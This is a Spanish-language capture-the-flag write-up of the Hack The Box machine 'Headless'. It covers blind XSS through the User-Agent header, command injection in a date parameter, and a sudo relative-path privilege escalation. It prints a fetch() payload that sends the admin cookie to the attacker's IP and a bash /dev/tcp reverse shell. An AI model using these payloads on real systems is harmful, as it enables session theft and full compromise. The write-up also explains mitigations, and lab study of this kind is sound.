---
titulo: "Headless"
fecha: 2026-12-23
plataforma: htb
so: linux
dificultad: Fácil
estado: publicado
tecnicas: [enumeracion-web, xss, robo-de-cookie, inyeccion-de-comandos, reverse-shell, sudo-misconfig]
herramientas: [nmap, feroxbuster, burpsuite, python3, nc]
htb: "https://app.hackthebox.com/machines/Headless"
---

# Headless

[![Icono de la máquina Headless en Hack The Box](capturas/headless-icono.png){ .maquina-icono }](https://app.hackthebox.com/machines/Headless)

## Resumen

Máquina **Linux** con una aplicación web en el puerto 5000. El formulario de soporte detecta los intentos de XSS y envía un informe al administrador con los datos de la petición, incluida la cabecera **`User-Agent`**, que se muestra sin sanear. Ese **blind XSS** permite robar la **cookie de administrador** y entrar en `/dashboard`, donde el parámetro `date` es vulnerable a **inyección de comandos**: shell como `dvir`.

La escalada a **root** aprovecha un script ejecutable con `sudo`, `syscheck`, que lanza `./initdb.sh` con una **ruta relativa**: ejecuta el fichero que haya en el directorio actual, y ese fichero lo puede poner el atacante.

## Reconocimiento

El TTL de la respuesta (63) apunta a un sistema **Linux**:

![Ping y TTL de Linux](capturas/headless-01-ping-linux.png)

Hay dos puertos abiertos: **SSH** (22) y una web en **Werkzeug / Python** (5000):

![Escaneo de puertos con nmap](capturas/headless-02-nmap-puertos.png)

## Enumeración

### La web del puerto 5000

La portada es una página en construcción con un enlace para enviar preguntas:

![Portada de la web](capturas/headless-03-web.png)

El *fuzzing* solo descubre dos rutas además de la portada, `/support` y `/dashboard`:

![Rutas encontradas con feroxbuster](capturas/headless-04-feroxbuster.png)

`/dashboard` existe, pero no nos deja entrar:

![Acceso no autorizado a /dashboard](capturas/headless-05-dashboard-no-autorizado.png)

### El formulario de soporte

`/support` es un formulario de contacto. Un mensaje normal no devuelve nada, así que probé con una alerta XSS en el campo del mensaje:

![Prueba de XSS en el mensaje](capturas/headless-06-xss-mensaje.png)

La web detecta el intento y avisa de que ha enviado un **informe a los administradores** con la información del navegador:

![Aviso de intento de ataque con los datos de la petición](capturas/headless-07-intento-detectado.png)

Esta página da las dos pistas de la máquina: alguien con más privilegios va a **leer ese informe**, y el informe contiene **las cabeceras de mi propia petición**.

### La cookie `is_admin`

Entre esas cabeceras está la cookie con la que la aplicación decide quién es administrador. Tiene dos partes separadas por un punto: un valor en Base64, que se decodifica como `"user"`, y una **firma**:

![Decodificación de la cookie](capturas/headless-08-cookie-base64.png)

Al ir firmada, no basta con cambiar `user` por `admin`: haría falta la clave secreta del servidor, que no aparece en ningún sitio de la web. El camino es **robarle la cookie al administrador**.

## Explotación

### Los intentos fallidos

Con Burp Suite probé el XSS campo por campo, incluido el email, que desde el navegador solo admite un formato válido. El único que activa la detección es `message`; los demás devuelven a `/support`:

![Prueba de XSS en el campo email con Burp](capturas/headless-09-xss-email-burp.png)

Después intenté que el mensaje cargara un script desde un servidor HTTP propio:

![Carga de un script remoto desde el mensaje](capturas/headless-10-script-remoto-mensaje.png)

Al servidor no llegó ninguna petición:

![El servidor HTTP no recibe nada](capturas/headless-11-servidor-sin-peticiones.png)

Eso no descartaba el blind XSS, solo ese campo: el mensaje **activa** el informe, pero no es donde se ejecuta el código.

### Blind XSS en el `User-Agent`

El informe muestra las cabeceras de la petición, que no se pueden editar desde el formulario pero sí al interceptarla. El ataque necesita dos piezas:

- En **`message`**, un payload que active la detección y haga que se envíe el informe.
- En **`User-Agent`**, el XSS que se ejecuta cuando el administrador lo abre.

```html
<script>fetch('http://10.10.15.231:80/?c='+encodeURIComponent(document.cookie))</script>
```

![Petición con el XSS en el User-Agent](capturas/headless-12-xss-user-agent.png)

Esta vez el servidor sí recibe la petición, con la cookie del administrador:

![Cookie del administrador recibida](capturas/headless-13-cookie-admin.png)

El `%3D` del registro es el signo `=` codificado en URL, por lo que el valor de la cookie empieza justo después, en `ImFkbWluIg`. Al sustituirla en la petición, `/dashboard` responde `200 OK`:

![Acceso a /dashboard con la cookie robada](capturas/headless-14-cookie-admin-burp.png)

**Impacto:** suplantación del administrador sin conocer su contraseña ni la clave con la que se firman las cookies.

### Inyección de comandos en `/dashboard`

El panel genera un informe de estado de la web a partir de una fecha:

![Panel de administración](capturas/headless-15-panel-admin.png)

Al interceptar la petición y añadir `;id` al parámetro `date`, la respuesta incluye la salida del comando:

![Inyección de comandos en el parámetro date](capturas/headless-16-inyeccion-comandos.png)

![Salida de id como dvir](capturas/headless-17-salida-id.png)

Para obtener una *reverse shell*, el payload se codifica en Base64 y se decodifica en el servidor, lo que evita problemas con los caracteres especiales:

![Payload codificado en Base64](capturas/headless-18-payload-base64.png)

Con `nc` a la escucha se recibe la shell como **`dvir`**, con acceso a la flag de usuario:

![Reverse shell como dvir y flag de usuario censurada](capturas/headless-19-shell-dvir.png)

**Impacto:** ejecución remota de comandos en el servidor con los permisos de `dvir`.

## Escalada de privilegios

### Análisis de `syscheck`

`dvir` puede ejecutar `/usr/bin/syscheck` con `sudo` y sin contraseña:

![Permisos de sudo de dvir](capturas/headless-20-sudo-syscheck.png)

Lo descargué a mi máquina para analizarlo:

![Descarga de syscheck](capturas/headless-21-descarga-syscheck.png)

No es un binario compilado, sino un script de Bash que se puede leer directamente:

![Código de syscheck](capturas/headless-22-syscheck-codigo.png)

Todos los comandos se llaman por su ruta absoluta menos uno. Si `initdb.sh` no está en ejecución, el script lo inicia así:

```bash
./initdb.sh 2>/dev/null
```

`./` es el **directorio desde el que se lanza el script**, no una ubicación fija.

### Suplantar `initdb.sh`

Basta con crear un `initdb.sh` propio y ejecutable en un directorio con escritura, como `/tmp`, y lanzar `syscheck` desde ahí:

```bash
#!/bin/bash

sh -i >& /dev/tcp/10.10.15.231/5555 0>&1
```

```bash
sudo /usr/bin/syscheck
```

El script se ejecuta con privilegios de root, así que la *reverse shell* también:

![Ejecución de syscheck y shell como root](capturas/headless-23-root.png)

**Impacto:** compromiso total del sistema.

![Máquina completada](capturas/headless-24-solved.png)

## Puntos débiles expuestos

| Debilidad | Qué permite al atacante |
| --- | --- |
| Cabeceras de la petición mostradas sin sanear en el informe | Ejecutar JavaScript en el navegador del administrador |
| Cookie `is_admin` accesible desde JavaScript | Robar la sesión de administrador |
| Parámetro `date` concatenado en un comando del sistema | Ejecución remota de comandos como `dvir` |
| Script con `sudo` que llama a `./initdb.sh` | Escalada directa a `root` |

## Mitigación

- **XSS:** escapar en la salida **todos** los datos que controla el cliente, también las cabeceras HTTP, y añadir una política CSP que limite la ejecución de scripts.
- **Cookie de sesión:** marcarla como **`HttpOnly`** para que JavaScript no pueda leerla. La firma evita que se falsifique, pero no que se robe.
- **Inyección de comandos:** validar que `date` sea una fecha y no construir comandos de shell con datos del usuario.
- **Script con `sudo`:** llamar a `initdb.sh` por su **ruta absoluta**, en un directorio donde solo `root` pueda escribir.

## Lo que me costó

Todo el rato cometí el mismo error: no interceptar la petición y no fijarme en los campos que mandaba, que se cargan en el HTML pero que no puedo editar directamente desde el formulario. Me centré en el mensaje y ahí no estaba el problema.

Me quedo con una regla: si una web me enseña datos de mi propia petición, pruebo `<b>hola</b>` en cada uno que pueda modificar.
